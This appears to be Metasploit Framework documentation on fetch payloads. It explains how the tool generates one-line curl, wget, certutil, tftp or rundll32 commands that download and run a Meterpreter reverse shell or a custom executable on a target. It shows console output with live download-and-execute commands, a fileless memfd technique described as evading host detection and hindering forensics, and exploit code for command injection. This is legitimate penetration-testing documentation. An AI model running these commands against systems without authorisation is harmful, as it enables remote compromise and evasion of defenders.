# Fetch Payloads

## What Are Fetch Payloads?
Fetch payloads are adapted, command-based payloads use network-enabled binaries on a remote host to download binary 
payloads to that remote host.  Adapted payloads are just payloads where we have bolted an extra feature on top of
existing payloads to modify the behavior.  In this case, you can still use all your favorite binary payloads and
transports, but we've added an optional fetch payload adapter on top to stage the payloads using a networking binary and
server.  They function similarly to some Command Stagers, but are based on the payload side rather than the exploit side
to simplify integration and portability.  Fetch payloads are a fast, easy way to get a session on a target that has a
command injection or code execution vulnerability *and* a known binary with the ability to download and store
a file.

## Terminology
In the following documentation, it is useful to agree on certain terms to use so we don't get confused or confusing.
`Fetch Payload` - The command to execute on the remote host to retrieve and execute the `Served Payload`
`Fetch Binary` - The binary we are using on the remote host to download the Served Payload.  Examples might be WGET,
cURL, or Certutil.
`Fetch Protocol` - The protocol used to download the served payload, for example HTTP, HTTPS or TFTP.
`Fetch Listener` - The server hosting the served payload.
`Fetch Handler` - The same as `Fetch Listener`
`Served Payload` - The underlying payload we want to execute.  We also might call this the `Adapted Payload`.
`Served Payload Handler` -  The handler for the served payload. This is just a standard payload like 
`meterpreter/reverse_tcp` or `shell_reverse_tcp`.

## Organization
Unlike Command Stagers which are organized by binary, Fetch Payloads are organized by server. Currently, we support
HTTP, HTTPS, FTP, SMB, and TFTP servers. Once you select a fetch payload, you can select the binary you'd like to run on the
remote host to download the served payload prior to execution.

Here is the naming convention for fetch payloads:
`<cmd>/<platform>/<fetch protocol>/served_payload`
For example:
`cmd/linux/https/x64/meterpreter/reverse_tcp` Will do four things:

1. Create a `linux/x64/meterpreter/reverse_tcp` elf binary to be the served payload.
2. Serve the above served payload on an HTTPS server
3. Start a served payload handler for the served payload to call back to
4. Generate a command to execute on a remote host that will download the served payload and run it.

Fetch payloads do not support `EXE::Custom`. That option disables the payload handler, which also prevents the fetch
listener from starting. Remove any module or global `EXE::Custom` setting before using a fetch payload. Use the
`custom` payloads below to supply an existing executable. Native executable/dropper targets and
[[command stagers|How-to-use-command-stagers.md]] continue to support `EXE::Custom`.

### Custom Executables

Select `cmd/<platform>/<protocol>/<arch>/custom` to serve and execute an existing file. Set `PAYLOADFILE` to its absolute
path on the machine running Metasploit. The fetch listener serves the original bytes without generating an executable,
adding shellcode, or applying payload prepend stubs.

The available combinations are:

| Platform | Protocols | Architectures | Required file |
| --- | --- | --- | --- |
| Linux | `http`, `https`, `ftp`, `tftp` | `aarch64`, `armbe`, `armle`, `loongarch64`, `mips64`, `mipsbe`, `mipsle`, `ppc`, `ppc64`, `riscv32le`, `riscv64le`, `x64`, `x86` | ELF executable or position-independent executable |
| Windows | `http`, `https`, `ftp` | `aarch64`, `x64`, `x86` | PE EXE |
| Windows | `tftp` | `aarch64`, `x64` | PE EXE |
| Windows | `smb` | `aarch64`, `x64` | PE DLL compatible with the SMB loader |

The file must be nonempty and match the selected platform and architecture. Fetch validates the ELF or PE headers and
rejects a mismatch before serving the file. These checks do not establish that the target has the file's required
runtime, shared libraries, or other dependencies. Choose a fixed architecture; `multi/custom` is not supported.

If the payloads do not appear after updating a source checkout, run `reload_all` in `msfconsole`, or use
`msfvenom --refresh-cache -l payloads` to rebuild and list the module metadata.

#### Generate a Linux Command and Start Its Listener

Replace the example address with one the target can reach, and select a download client installed on the target:

```msf
use payload/cmd/linux/http/x64/custom
set PAYLOADFILE /absolute/path/to/custom.elf
set FETCH_SRVHOST 192.0.2.1
set FETCH_SRVPORT 8080
set FETCH_URIPATH custom-test
set FETCH_COMMAND CURL
set FetchHandlerDisable false
generate -f raw
to_handler
```

Run the command emitted by `generate -f raw` on the target after the listener starts. `to_handler` starts
`exploit/multi/handler` as a job using the selected payload and its options. Alternatively, select the same custom
payload in a compatible command-execution exploit and let the exploit deliver the command. Stop the listener with
`jobs -k <job-id>` when it is no longer needed.

Custom payloads have no reverse-session `LHOST` default, so `FETCH_SRVHOST` must be set explicitly. Keep
`DisablePayloadHandler` and `FetchHandlerDisable` false when using the built-in listener. The fetch listener starts,
but no callback listener or Metasploit session is created for the supplied file. The executable is responsible for
its own output and behavior. Delivery options such as `FETCH_PIPE` and `FETCH_DELETE` still apply wherever the selected
adapter exposes them.

#### Windows EXE and SMB DLL

For an EXE, select a matching Windows HTTP, HTTPS, FTP, or TFTP payload. For example:

```msf
use payload/cmd/windows/https/x64/custom
set PAYLOADFILE /absolute/path/to/custom.exe
set FETCH_SRVHOST 192.0.2.1
set FETCH_URIPATH custom-exe
set FETCH_COMMAND CURL
generate -f raw
to_handler
```

Windows SMB uses the existing `rundll32 \\server\share\file.dll,0` invocation. Supply a DLL that performs the intended
work with that invocation, such as one that runs its code when the library is loaded. A normal EXE is rejected. The
generated UNC path uses TCP port 445, and the target must be able to access the offered SMB share under its SMB policy.
The built-in SMB fetch server allows guest authentication. Client policies that block guest access or require SMB
signing can prevent the download, including the default policies on recent Windows releases. See Microsoft's
[SMB security hardening documentation](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-security-hardening)
when diagnosing a failed connection.

```msf
use payload/cmd/windows/smb/x64/custom
set PAYLOADFILE /absolute/path/to/custom.dll
set FETCH_SRVHOST 192.0.2.1
set FETCH_URIPATH custom-test
set FETCH_FILENAME custom.dll
generate -f raw
to_handler
```

The generated SMB command is `rundll32 \\192.0.2.1\custom-test\custom.dll,0`.

#### Fileless Linux Custom Payloads

The existing `FETCH_FILELESS` modes also accept custom ELF files. Configure the matching Linux custom payload, then
set one of the following values before generating its command:

| Value | Behavior | Requirements |
| --- | --- | --- |
| `none` | Download the ELF to the configured destination and execute it | Writable destination |
| `python3.8+` | Create an anonymous memory file, download the ELF into it, and execute it | Linux 3.17 or later and Python 3.8 or later with `os.memfd_create` |
| `shell` | Use the architecture-specific shell loader to create an anonymous memory file | Linux 3.17 or later and a supported shell environment |
| `shell-search` | Look for a writable anonymous memory file; use the normal disk download if none is found | Linux 3.17 or later; a writable destination for the fallback |

For example, add `set FETCH_FILELESS python3.8+` to the Linux HTTP example above before `generate -f raw`. Select
`shell` or `shell-search` when the target lacks a suitable Python installation. `shell-search` can leave the supplied
ELF on disk when its fallback is used.

The [custom payload documentation](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/payload/custom.md)
includes reproducible marker binaries and verification steps. The standalone `custom` payload can also emit a local
file unchanged with `msfvenom -p custom PAYLOADFILE=/absolute/path/to/file -f raw`; use a fetch variant when a download
command and listener are needed.

## Fetch Multi
The Fetch Multi Arch payload (cmd/linux/http[s]/multi/<payload>) is a specific Linux Fetch payload type that identifies
the architecture of the target host during the execution of the command-based stager. The command-based stager embeds
the architecture as query strings in the download request so that the fetch server serves the right payload for the
target architecture. For some architectures like MIPS, the `uname -m` does not confer the endianness of a target, so
we also have the fetch payload report the endianness of `/bin/sh` to guarantee we send the correct elf architecture.
Limitations: 
1. The payload uses a query string to report the target arch, so it only works with HTTP[S] fetch protocol payloads.
2. We don't support much AARCH64 on Windows, and x86 is well-emulated on Windows hosts, so for now, this only supports
Linux.
3. Early implementations of fetch multi only return the `uname -m` value because according to Debian documentation, if
`uname -m` reported `mips`, the host was `mipsbe` and if it reported `mipsel`, the host was `mipsel`.  It turns out in
the wild, both `mipsel` and `mipsbe` hosts will report the `uname -m` value as `mips`. `mipsel` is by far the more
common endian value, so when a payload provides only the `uname -m` value of `mips` and no endian value (like the old
fetch payloads) we serve a `mipsel` payload.  Previously, when a payload reported only `mips` we served a `mipsbe`
payload because that's what the documentation suggested the endianness would be.

## A Simple Stand-Alone Example
The fastest way to understand Fetch Payloads is to use them and examine the output. For example, let's assume a Linux
target with the ability to connect back to us with  an HTTP connection and a command execution vulnerability.
First, let's look at the payload in isolation:
```msf
msf exploit(multi/ssh/sshexec) > use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > show options

Module options (payload/cmd/linux/http/x64/meterpreter/reverse_tcp):

Name                Current Setting  Required  Description
   ----                ---------------  --------  -----------
FETCH_COMMAND       CURL             yes       Command to fetch payload (Accepted: CURL, FTP, TFTP, TNFTP, WGET)
FETCH_FILENAME      YXeSdwsoEfOH     no        Name to use on remote system when storing payload
FETCH_SRVHOST       0.0.0.0          yes       Local IP to use for serving payload
FETCH_SRVPORT       8080             yes       Local port to use for serving payload
FETCH_URIPATH                        no        Local URI to use for serving payload
FETCH_WRITABLE_DIR                   yes       Remote writable dir to store payload
LHOST                                yes       The listen address (an interface may be specified)
LPORT               4444             yes       The listen port


View the full module info with the info, or info -d command.

msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > 
```

### Options
`FETCH_COMMAND` is the binary we wish to run on the remote host to download the adapted payload. The available values
depend on the selected protocol and platform; use `show options` to see the accepted clients. Linux clients include
`CURL FTP GET TFTP TNFTP WGET`, and Windows clients include `CURL FTP TFTP CERTUTIL`. SMB uses `rundll32` directly.

`FETCH_SRVHOST` is the IP where the server will listen.

`FETCH_SRVPORT` is the port where the server will listen.

`FETCH_URIPATH` is the URI corresponding to the payload file.  The default value is deterministic based on the
underlying payload so a payload created in msfvenom will match a listener started in Framework assuming the underlying
served payload is the same.

### Dependent Options
`FETCH_FILELESS` is an option that specifies a method to modify the fetch command to download the binary payload to
memory rather than disk before execution, thus avoiding some HIDS and making forensics harder.  Currently, there are
three options: `shell`, `shell-search` and `python3.8+`. All of these require the target to be running Linux Kernel 3.17 or above.
This option is only available when the platform is Linux. It should be noted that when using `shell-search`, the fetch command
searches for an anonymous file handle it can write to, and on some restricted systems or with a low-privileged user, it might not find
a file handle it can write to. For that reason, the `shell-search` fetch command contains a fail-safe mechanism, which adds
a standard fetch command as backup. This means that if the `shell-search` fetch command cannot find a suitable anonymous
file handle, it executes the standard fetch command that downloads the adapted payload.

`FETCH_FILENAME` is the name used for the served file. Ordinary Windows fetch commands append `.exe` when necessary;
Windows SMB preserves the filename and defaults to `test.dll`. The default for other payloads is random. On Linux,
this option is shown when `FETCH_FILELESS` is `none` and also supplies the destination for the `shell-search` fallback.

`FETCH_PIPE` is a binary flag that will create a second resource containing the original fetch command to run and then
will produce a much shorter command to run on the host that will download the original fetch command and pipe it
directly to the target's shell.  Use this option if there is a limit on the command size as it will result in a much
smaller original command.  When set to true, the `FETCH_URIPATH` option is used for the pipe command resource uri and
the default `FETCH_URIPATH`value is used for the original binary payload uri.
This option is only available when the fetch  transport is HTTP or HTTPS and the payload platform is Linux with the 
`FETCH_COMMAND` set to `CURL` or `WGET` or the platform is Windows and the `FETCH_COMMAND` is `CURL`

`FETCH_WRITABLE_DIR` is the directory on the remote host where we'd like to store the served payload prior to execution.
This value is not supported by all fetch binaries.  If you set this value and it is not supported, it will generate an error.
This option is only available when `FETCH_FILELESS` is set to `none`

The remaining options will be the options available to you in the served payload; in this case our served payload is
`linux/x64/meterpreter/reverse_tcp` so our only added options are `LHOST` and `LPORT`.  If we had selected a different
payload, we would see different options.

### Fileless Execution

Linux payloads, including custom ELF payloads, support fileless execution through `FETCH_FILELESS`. Its default is
`none`; the other values are `python3.8+`, `shell-search`, and `shell`. These modes attempt to execute the ELF from an
anonymous file handle. `shell-search` can fall back to downloading the executable to disk when it cannot find a
suitable handle.

The `shell-search` option searches for available anonymous file handles available on the system, copies the payload into the one it finds, and executes the payload from that handle. This method uses `POSIX` commands only so that it can be run in any shell. 

The `shell` option uses a slightly different approach: it runs the assembly stub from a shell, creates an anonymous file handle inside of the shell process, copies the payload into a new handle, and then runs it. Finally, it will kill the original shell process, leaving the payload running as *orphan* process. This method uses a syscall `memfd_create` to create an anonymous file handle. 
This option can be used in any Linux shell. 

The `python3.8+` option uses the same technique as the `shell` option. However, it all happens in Python code. It will call the `os.memfd_create` function, which will create an anonymous file handle from the Python process. Then, it uses `os.system` to copy the payload into a new file handle and execute it. This option requires Python version 3.8 or higher on the target machine.
### Generating the Fetch Payload
```msf
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > set FETCH_COMMAND WGET
FETCH_COMMAND => WGET
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > set FETCH_SRVHOST 10.5.135.201
FETCH_SRVHOST => 10.5.135.201
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > set FETCH_SRVPORT 8000
FETCH_SRVPORT => 8000
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > set LHOST 10.5.135.201
LHOST => 10.5.135.201
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > set LPORT 4567
LPORT => 4567
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > generate -f raw
wget -qO ./YXeSdwsoEfOH http://10.5.135.201:8000/3cP1jDrJ3uWM1WrsRx3HTw; chmod +x ./YXeSdwsoEfOH; ./YXeSdwsoEfOH &
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > 
```

You can see the fetch payload generated:
`wget -qO ./YXeSdwsoEfOH http://10.5.135.201:8000/3cP1jDrJ3uWM1WrsRx3HTw; chmod +x ./YXeSdwsoEfOH; ./YXeSdwsoEfOH &`
This command downloads the served payload, marks it as executable, and then executes it on the remote host.

### Starting the Fetch Server
When you start the `Fetch Handler`, it starts the server hosting the binary payload and, when the served payload has
a session handler, that handler as well. Custom executable payloads start only the fetch listener. With `verbose` set
to `true`, you can see both handlers start for a reverse Meterpreter payload:
```msf
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > to_handler
[*] wget -qO ./YBybOrAmkV http://10.5.135.201:8000/3cP1jDrJ3uWM1WrsRx3HTw; chmod +x ./YBybOrAmkV; ./YBybOrAmkV &
[*] Payload Handler Started as Job 0
[*] Fetch Handler listening on 10.5.135.201:8000
[*] http server started
[*] Started reverse TCP handler on 10.5.135.201:4567 
```

### Fetch Handlers and Served Payload Handlers
The Fetch Handler is tracked with the Served Payload Handler, so you will only see the Served Payload Handler under
`Jobs`, even though the Fetch Handler is listening:
```msf
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > jobs -l

Jobs
====

  Id  Name                    Payload                                     Payload opts
  --  ----                    -------                                     ------------
  0   Exploit: multi/handler  cmd/linux/http/x64/meterpreter/reverse_tcp  tcp://10.5.135.201:4567

msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > netstat -ant | grep 8000
[*] exec: netstat -ant | grep 8000

tcp        0      0 10.5.135.201:8000       0.0.0.0:*               LISTEN     

```
Killing the Served Payload handler will kill the Fetch Handler as well:
```msf
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > jobs -k 0
[*] Stopping the following job(s): 0
[*] Stopping job 0
msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > netstat -ant | grep 8000
[*] exec: netstat -ant | grep 8000

msf payload(cmd/linux/http/x64/meterpreter/reverse_tcp) > 
```

## Using Fetch Payloads on the Fly
One really nice thing about Fetch Payloads is that it gives you the ability to execute a binary payload very quickly,
without relying on a session in framework or having to get a payload on target.  If you have a shell session or even a
really odd situation where you can execute commands, you can get a session in framework quickly without having to upload
a payload manually. Follow the steps above and run the provided command. Select a standard Framework payload to open
a session, or select a [custom executable payload](#custom-executables) to serve and run an existing EXE, ELF, or
compatible Windows SMB DLL.

## Fetch Pipe
If space is at a premium, you can use the `FETCH_PIPE` option.  When using `FETCH_PIPE`, the fetch server hosts two
resources: the original binary and then the generated fetch command.  In the place of the original command, the command
generated will be a much smaller command to download the original command and pipe it into the shell.
The following example shows both the original command to download and execute the binary and the command to pipe the
original fetch command directly to the shell.  Since this requires two downloads, it is less stealthy, but the
command to run on the target is significantly shorter.
``` msf
msf payload(cmd/windows/http/x64/meterpreter_reverse_tcp) > to_handler
[*] Command served: curl -so %TEMP%\DpRdBIfeyax.exe http://10.5.135.117:8080/zw3LGTh9FtaLJ4bCQRAWdw & start /B %TEMP%\DpRdBIfeyax.exe

[*] Command to run on remote host: curl -s http://10.5.135.117:8080/test|cmd
```

## Using it in an exploit
Using Fetch Payloads is no different than using any other command payload.  First, give users access to the Fetch
payloads for a given platform by adding a target that supports `ARCH_CMD` and the desired platform, either `windows` or
`linux`.  Once the target has been added, you can get access to the command by invoking `payload.encoded` and use it as
the command to execute on the remote target.

### Example paired with CmdStager
There is likely to be some overlap between fetch payloads and command stagers.  Let's talk briefly about how to support 
both in an exploit.  Please see the documentation on Command Stagers for required imports and specifics for command
stagers.  in this case, I'm only documenting the changes to make so that fetch payloads will work alongside command
stagers or to use fetch payloads in the style of command stagers, which I suggest you do.

In this case, I've modified the code provided in the command stager documentation to support both linux and unix command
payloads.  All I did was give an array value for the `Platform` value and change the`Type` to something more generic:
``` ruby
'Targets'   =>
  [
    [ 'Linux Command',
      {
        'Arch' => [ ARCH_CMD ],
        'Platform' => [ 'unix', 'linux' ],
        'Type' => :nix_cmd
      }
    ]
  ]
```

For the `execute_command` method, nothing changes:

```ruby
def execute_command(cmd, _opts = {})
populate_values if @sid.nil? || @token.nil?
uri = datastore['URIPATH'] + '/vendor/htmlawed/htmlawed/htmLawedTest.php'

    send_request_cgi({
      'method' => 'POST',
      'uri' => normalize_uri(uri),
      'cookie' => 'sid=' + @sid,
      'ctype' => 'application/x-www-form-urlencoded',
      'encode_params' => true,
      'vars_post' => {
        'token' => @token,
        'text' => cmd,
        'hhook' => 'exec',
        'sid' => @sid
      }
    })
end
```

The only change in the exploit method is the use of the more generic `Type` value in the case statement.  Nothing else
needs to change.

```ruby
  def exploit
    print_status("Executing #{target.name} for #{datastore['PAYLOAD']}")
    case target['Type']
    when :nix_cmd
      execute_command(payload.encoded)
    when :linux_dropper
      execute_cmdstager
    end
  end
```

If you have an exploit that already supports Unix Command payloads and you'd like it to support Linux Command payloads
like Fetch Payloads, you can simply add the `linux` value to the platform array:

```ruby
'Nix Command',
  {
    'Platform' => [ 'unix', 'linux' ],
    'Arch' => ARCH_CMD,
    'Type' => :unix_cmd,
  }
```

## Supported Commands
### Windows And Linux Both
#### `CURL` 
cURL comes pre-installed on Windows 10 and 11, and it is incredibly common on linux platforms and the options are very
standardized across releases and platforms.  This makes cURL a good default choice for both Linux and Windows 
targets. Fetch supports cURL with HTTP, HTTPS, and TFTP where the selected adapter offers `CURL`.

#### `FTP`

Fetch includes an FTP server. Linux `FTP` commands require a client that supports URL-style downloads; the supported
clients can retrieve from FTP, HTTP, and HTTPS servers. Windows FTP payloads use `ftp.exe` with anonymous login and
binary transfer, and require `FETCH_SRVPORT` to be `21`. FTP listeners serve each file once by default; set
`FETCH_SRVONCE` to `false` when repeated downloads are needed.

#### `TFTP` 
The TFTP binary is useful only in edge cases because of a long list of limitations:
1) It is a Windows feature, but it is turned off by default on Windows Vista and later.
2) While you are likely to find it on Linux and Unix hosts, the options are not standard across releases.
3) The TFTP binary included in many Linux systems and all Windows systems does not allow for the port to be configured,
nor does it allow for the destination filename to be configured, so `FETCH_SRVPORT` must always be set to 69 and 
`FETCH_WRITABLE_DIR` and `FETCH_FILENAME` must be empty.  Listening on port 69 in Framework can be problematic, so I
suggest that you use the advanced option `FetchListenerBindPort` to start the server on a different port and redirect
the connection with a tool like iptables to a high port.
For example, if you are on a linux host with iptables, you can execute the following commands to redirect a connection
on UDP port 69 to UDP port 3069:
`sudo iptables -t nat -I PREROUTING -p udp --dport 69 -j REDIRECT --to-ports 3069`
`sudo iptables -t nat -I OUTPUT -p udp -d 127.0.0.1 --dport 69 -j REDIRECT --to-ports 3069`
Then, you can set `FetchListenerBindPort` to 3069 and get the callback correctly.
4) Because tftp is a udp-based protocol and because od the implementation of the server within Framework, each time you
start a tftp fetch handler, a new service will start:
```msf
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > jobs

Jobs
====

  Id  Name                    Payload                                       Payload opts
  --  ----                    -------                                       ------------
  2   Exploit: multi/handler  cmd/windows/tftp/x64/meterpreter/reverse_tcp  tcp://10.5.135.201:4444

msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > set LPORT 4445
LPORT => 4445
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > to_handler

[*] Command to run on remote host: curl -so plEYxIdBQna.exe tftp://10.5.135.201:8080/test1 & start /B plEYxIdBQna.exe
[*] Payload Handler Started as Job 4

[*] starting tftpserver on 10.5.135.201:8080
[*] Started reverse TCP handler on 10.5.135.201:4445 
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > jobs

Jobs
====

  Id  Name                    Payload                                       Payload opts
  --  ----                    -------                                       ------------
  2   Exploit: multi/handler  cmd/windows/tftp/x64/meterpreter/reverse_tcp  tcp://10.5.135.201:4444
  4   Exploit: multi/handler  cmd/windows/tftp/x64/meterpreter/reverse_tcp  tcp://10.5.135.201:4445

msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > netstat -an | grep 8080
[*] exec: netstat -an | grep 8080

udp        0      0 10.5.135.201:8080       0.0.0.0:*                          
udp        0      0 10.5.135.201:8080       0.0.0.0:*                          
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > set FETCH_URIPATH test4
FETCH_URIPATH => test4
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > set LPORT 8547
LPORT => 8547
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > to_handler

[*] Command to run on remote host: curl -so DOjmRoCOSMn.exe tftp://10.5.135.201:8080/test4 & start /B DOjmRoCOSMn.exe
[*] Payload Handler Started as Job 5

[*] starting tftpserver on 10.5.135.201:8080
[*] Started reverse TCP handler on 10.5.135.201:8547 
msf payload(cmd/windows/tftp/x64/meterpreter/reverse_tcp) > netstat -an | grep 8080
[*] exec: netstat -an | grep 8080

udp        0      0 10.5.135.201:8080       0.0.0.0:*                          
udp        0      0 10.5.135.201:8080       0.0.0.0:*                          
udp        0      0 10.5.135.201:8080       0.0.0.0:*                          

```
There is nothing to stop you from creating a race condition by starting multiple tftp servers with the same IP, port,
and `FETCH_URI` value but serving different payloads.  This will result in a race condition where the payload served is
non-deterministic.


### Windows Only
#### `Certutil`
Certutil is a great choice for Windows targets- it is likely to be present on most recent releases of Windows and is 
highly configurable.  The one troublesome aspect is that there is no insecure mode for Certutil, so if you are using
Certutil with the HTTPS protocol, the certificate must be correct and checked.  It supports `HTTP` and `HTTPS`
protocols.

### Linux Only
#### `TNFTP`
TNFTP (not to be confused with TFTP) is a newer version of FTP.  It is exactly the same as modern FTP, but sometimes both the legacy FTP and TNFTP are
present on a system, so the command will be `tnftp` rather than `ftp`.

#### WGET
WGET is likely the first choice for a linux-only target.  It supports both HTTPS and HTTP and all Fetch payload options.
It is ubiquitous on Linux hosts and very standard, making it an excellent choice.
